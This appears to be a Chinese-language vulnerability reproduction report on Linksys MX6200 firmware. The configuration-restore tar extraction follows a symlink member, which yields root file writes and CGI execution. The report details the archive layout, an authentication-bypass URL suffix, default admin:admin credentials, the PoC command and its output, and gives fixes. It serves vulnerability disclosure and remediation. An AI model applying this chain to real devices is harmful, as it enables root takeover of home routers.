# jcgi restoreconfiguration 配置还原 tar 解包符号链接跟随：以 root 任意写文件并执行 CGI

**复现结果：PASS**

| 项目 | 值 |
|---|---|
| 漏洞编号 | VULN-jcgi-restore-tar-symlink |
| 目标软件 | Linksys MX6200 (Velop Pro 6E) 固件 1.0.14.216738 |
| 实验镜像 | mx6200:1.0.14.216738（sha256:30a8cc61a9ef8c879fb8c485297d091eb89bcb96972168651a8f730b4c173f86） |
| 严重性（CVSS 3.1） | 7.2（`CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H`，需管理员凭据）；结合 `VULN-default-admin-creds`（出厂默认 admin/admin 未强制修改）可无先验凭据直达，等价 PR:N → 9.8（`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`） |
| PoC | poc/VULN-jcgi-restore-tar-symlink.py |
| 证据 | evidence/VULN-jcgi-restore-tar-symlink.pcap（269 帧，sha256 d277cd3d591384954e2cb0c3a9231bb384762bfeb3245c5353a3c39ebfe5a5be） |
| 本次 nonce | RV-09b98c929cfad2ce |
| 复现日期 | 2026-12-19（UTC） |
| 验证方式 | repro-verify.sh 重跑 PoC 并校验 PCAP 含本次 nonce |

## 结论

`/www/ui/cgi/jcgi.cgi`（lighttpd 以 `/jcgi/` → `/www/jcgi/index.cgi` 暴露）的 `restoreconfiguration` 动作把 multipart 上传流式写入 `/tmp/var/config/jcgi.tmp`，按 `0x0002\n<len>\n<tar.gz>` 解析后以 root 执行 `cd / && tar -xzf /tmp/var/config/jcgi.tmp tmp/syscfg.tmp var/config/ipa`。BusyBox tar 1.25.1 在按名字挑选归档成员时，会跟随归档内先出现的符号链接成员：归档案中放 `tmp/syscfg.tmp -> /` 的 symlink 成员，再放 `tmp/syscfg.tmp/www/...` 成员，解包就会沿符号链接把文件写到 `/www/...`。

实测：以默认管理员 `admin:admin`（multipart 的 `X-JNAP-Authorization` 通过 jcgi 自身的 `sc:isvalidauth` 校验；外层 lighttpd Basic 认证用 `/factory.cgi` 后缀绕过，见 `VULN-lt-auth-bypass`）向 `POST /jcgi/index.cgi/factory.cgi` 上传上述 tar：
- `/www/jcgi_probe_<nonce>.txt`（静态文件，写入前 404）→ 200 且内容为 `JCGI-SYMLINK-PROBE <nonce>`；
- `/www/jcgi_rce_<nonce>.cgi`（`#!/bin/sh` 脚本）经 `/jcgi_rce_<nonce>.cgi/factory.cgi` 触发 → 200，响应体 `JCGI-RCE-PROBE <nonce>` + `uid=0 gid=0 groups=0`。

## 根因

`jcgi.cgi:150-216` 的 `restoreconfiguration` 处理（版本号、长度校验后）：

```lua
-- jcgi.cgi:192
local cmd = 'rm -rf ' .. ipaCachePath .. ' && cd / && tar -xzf ' .. tmpFilePath .. ' tmp/syscfg.tmp var/config/ipa && touch /tmp/ipa/.lockedout > /dev/null 2>&1'
...
verify(os.execute(cmd) == 0, 'ErrorExtractArchiveFailed')
```

tar 由 BusyBox 1.25.1 提供（`/bin/tar -> busybox`）。指定成员名时 BusyBox tar 按名字前缀/精确匹配选择成员，但解包动作不做符号链接防护：归档成员顺序 `tmp/syscfg.tmp`（symlink → `/`）之后，任何 `tmp/syscfg.tmp/<path>` 成员都会打开并写入 `/tmp/syscfg.tmp/<path>`，即沿 symlink 落到 `/` 下 `<path>`。tar 命令行的 `tmp/syscfg.tmp` 选择参数恰好允许这些前缀成员被选中。

PoC 归档共 4 个成员：`tmp/syscfg.tmp`（symlink → `/`）、`tmp/syscfg.tmp/www/jcgi_probe_<nonce>.txt`、`tmp/syscfg.tmp/www/jcgi_rce_<nonce>.cgi`、`var/config/ipa`（确保 tar 返回 0）。解包后 `tmp/syscfg.tmp` 是符号链接到目录 `/`，随后 `io.open('/tmp/syscfg.tmp','r')` 读出为空，处理函数返回 `ErrorReadingTempSyscfgFile`（响应体），但写到 `/www` 的 root 文件已落盘——错误发生在写入之后，不影响利用。CGI 本身以 root 运行（lighttpd 未降权启动），所以写出的 CGI 被 root 执行。

认证链：`jcgi.cgi` 自己校验 multipart 中的 `X-JNAP-Authorization: Basic ...`（`isValidBasicAuth` → `sc:isvalidauth(username,password)`），本固件出厂 `http_admin_password` 对应默认口令 `admin:admin`（`VULN-default-admin-creds`）；lighttpd 层的 Basic 认证因 `VULN-lt-auth-bypass`（URL 追加 `/factory.cgi`）被跳过。因此上传不需要知道任何非默认凭据。

## 前置条件

- 目标 443/HTTP 端口可达；
- 管理员凭据：默认 `admin:admin` 即可（`restoreconfiguration` 的 `isValidBasicAuth` 用 `sc:isvalidauth`，与 JNAP 默认凭据同一套）；如已改密则需管理员口令；
- 无其他前置（不需要已登录会话）。

## 对照与触发

- 载体：明文 HTTP 端口 `core/GetDeviceInfo`（携带 nonce），200 OK。
- 对照 1：无 HTTP Basic 凭据直接 `POST /jcgi/index.cgi` → **401**（lighttpd 拦截）。
- 对照 2：经 `/jcgi/index.cgi/factory.cgi` + 错误口令 `admin:wrong` → **200**，`{"result": "ErrorUnauthorized"}`（jcgi 自身校验拒绝）。
- 基线：`GET /jcgi_probe_<nonce>.txt` → **404**。
- 触发：经 `/jcgi/index.cgi/factory.cgi` + `admin:admin`，`X-JNAP-Action: restoreconfiguration`，upload=0x0002 配置包 → **200**，`{"result": "ErrorReadingTempSyscfgFile"}`（tar 已解包、文件已写入）。
- 回读：`GET /jcgi_probe_<nonce>.txt` → **200**，`JCGI-SYMLINK-PROBE RV-09b98c929cfad2ce`。
- 执行：`GET /jcgi_rce_<nonce>.cgi/factory.cgi` → **200**，`JCGI-RCE-PROBE RV-09b98c929cfad2ce` + `uid=0 gid=0 groups=0`。
- 对照 3：无绕过后缀 `GET /jcgi_rce_<nonce>.cgi` → **401**。
- 服务存活：`GET /ui/local/static/favicon.ico` → **200**。

## 影响

- 以 root 任意写文件（写 `/www` 任意路径、`/etc`、`/tmp` 等）；写 `/www/*.cgi` 即得 root 命令执行（本 PoC 已做到）。
- 可覆盖既有 CGI（如 `/www/sysinfo.cgi`、`/www/ezwifi_cfg.cgi`）、`/etc/init.d/*` 脚本等实现持久化；也可写 `/tmp/.htpasswd` 改管理员口令。
- 与 `VULN-lt-auth-bypass`、`VULN-default-admin-creds` 组合时，未认证攻击者可直接拿到 root RCE。

## 证据与绑定

- PCAP：`evidence/VULN-jcgi-restore-tar-symlink.pcap`，sha256 `d277cd3d591384954e2cb0c3a9231bb384762bfeb3245c5353a3c39ebfe5a5be`，269 帧，抓包接口 `lo0`，BPF 过滤 `tcp port 56970 or tcp port 56971`。
- 抓包窗口（UTC）：2026-12-19T05:22:41Z → 2026-12-19T05:22:42Z。
- 本次 nonce：`RV-09b98c929cfad2ce`。PoC 把 `REPRO_NONCE` 以 `X-Repro-Nonce` 请求头带进明文 HTTP 请求（HTTPS 端口上的请求被 TLS 加密，故 HTTPS PoC 另向明文 HTTP 端口发一次带 nonce 的 JNAP 请求作为绑定载体）；PCAP 原始字节中可检出该 nonce。
- 复跑命令（在同一实验网关上）：

```bash
REPRO_NONCE=RV-09b98c929cfad2ce python3 poc/VULN-jcgi-restore-tar-symlink.py --target https://127.0.0.1:56971
```
- 校验命令：`repro-verify.sh poc/VULN-jcgi-restore-tar-symlink.py --target https://127.0.0.1:56971 --cve VULN-jcgi-restore-tar-symlink --pcap evidence/VULN-jcgi-restore-tar-symlink.pcap --nonce RV-09b98c929cfad2ce --report REPORT-VULN-jcgi-restore-tar-symlink.md --update-manifest`（本报告撰写时已执行）。

## PoC 实测输出

```text
target=https://127.0.0.1:56971 host=127.0.0.1 https=56971 http=56970 nonce=RV-09b98c929cfad2ce
[PASS] HTTP nonce carrier: core/GetDeviceInfo over plain HTTP: HTTP 200 result=OK
[PASS] control: direct POST /jcgi/index.cgi without credentials -> 401: HTTP 401
[PASS] control: bypass URL with wrong credential -> ErrorUnauthorized: HTTP 200 body[:160]='{\n"result": "ErrorUnauthorized"\n}'
[PASS] baseline: probe file absent -> 404: HTTP 404
[PASS] trigger: restoreconfiguration via /jcgi/index.cgi/factory.cgi accepted as admin: HTTP 200 body[:160]='{\n"result": "ErrorReadingTempSyscfgFile"\n}'
[PASS] write: symlinked tar member created /www/jcgi_probe_<nonce>.txt: HTTP 200 body='JCGI-SYMLINK-PROBE RV-09b98c929cfad2ce\n'
[PASS] exec: written CGI runs as root (uid=0): HTTP 200 body='JCGI-RCE-PROBE RV-09b98c929cfad2ce\nuid=0 gid=0 groups=0\n'
[PASS] control: written CGI without bypass suffix -> 401: HTTP 401
[PASS] server alive: /ui/local/static/favicon.ico -> 200: HTTP 200
REPRO_VERDICT: PASS jcgi restoreconfiguration (admin:admin via bypass URL /jcgi/index.cgi/factory.cgi) 解包 tar 时跟随符号链接成员 tmp/syscfg.tmp -> /，把 /www/jcgi_probe_<nonce>.txt 与 /www/jcgi_rce_<nonce>.cgi 以 root 写入；触发该 CGI 返回 JCGI-RCE-PROBE <nonce> + uid=0(root)
```

## 边界与未验证部分

- 只动态验证了「symlink 成员 → 写 /www 下静态文件 + CGI 以 root 执行」这一条路径；借助该原语还可写 `/etc`、`/tmp/.htpasswd`、覆盖脚本等，未逐一实测。
- 只验证了 `0x0002`（未加密）配置包；`0x0003`（AES）路径未在 PoC 中走。备份/还原的 AES 口令是硬编码常量（`jcgi.cgi:26` `hashVal`），未作为独立发现评分。
- 因 `tmp/syscfg.tmp` 变成符号链接，`ErrorReadingTempSyscfgFile` 是预期响应（写入发生在该错误之前），未让 `sc:setall` 成功执行（即未验证「任意 syscfg 写」的二次利用）。
- qemu-user 下 lighttpd/CGI 以 root 运行，与固件「lighttpd 由 init 以 root 启动、CGI 不降权」的语义一致；未在真实硬件上验证。
- 该 PoC 会在 `/www` 写入两个文件，复跑前建议用新容器（探针文件名含 nonce，重复跑不冲突，但基线 404 检查需文件不存在）。

## 修复建议

- restore 的 tar 解包不要依赖成员名选择：在解包前先列成员并拒绝任何符号链接/硬链接成员、拒绝 `..` 与绝对路径；或先解到独立临时目录再用 `-C` 限制并校验每个成员的 realpath。
- 解包与写 syscfg 时使用最低权限账户；lighttpd CGI 以非 root 运行。
- 同时修复 `VULN-lt-auth-bypass`（认证排除规则锚定）与 `VULN-default-admin-creds`（出厂强制改密）。
- 备份/还原加密口令不应硬编码在固件中；`0x0003` 应由设备唯一密钥派生。
